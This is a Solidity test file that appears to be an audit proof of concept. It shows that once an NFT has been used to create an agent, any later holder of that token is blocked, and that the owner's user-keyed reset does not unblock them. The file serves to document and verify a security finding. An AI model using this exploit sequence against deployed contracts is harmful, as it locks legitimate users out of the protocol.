// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = address(0xA11CE);
        address bob = address(0xB0B);

        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // Before probe: Bob legitimately creates an agent with a fresh NFT.
        nft.mint(bob, 456);
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(1)),
            "proposal",
            address(0),
            "url",
            456
        );
        vm.prank(bob);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attacker Alice uses token 123, marking it Pickup.
        nft.mint(alice, 123);
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal", address(0), "url", 123);

        // Simulate transfer of the used NFT to Bob.
        nft.mint(bob, 123);

        // After probe: Bob's fresh operation with the transferred token must revert.
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(3)),
            "proposal",
            address(0),
            "url",
            123
        );
        vm.prank(bob);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should fail");

        // Owner attempts remediation keyed by Alice (original user), not token.
        blueprint.resetAgentCreationStatus(alice, 123);

        // Hypothesis: reset is user-keyed, so Bob remains blocked.
        vm.prank(bob);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(bytes32(uint256(4)), "proposal", address(0), "url", 123);
    }
}
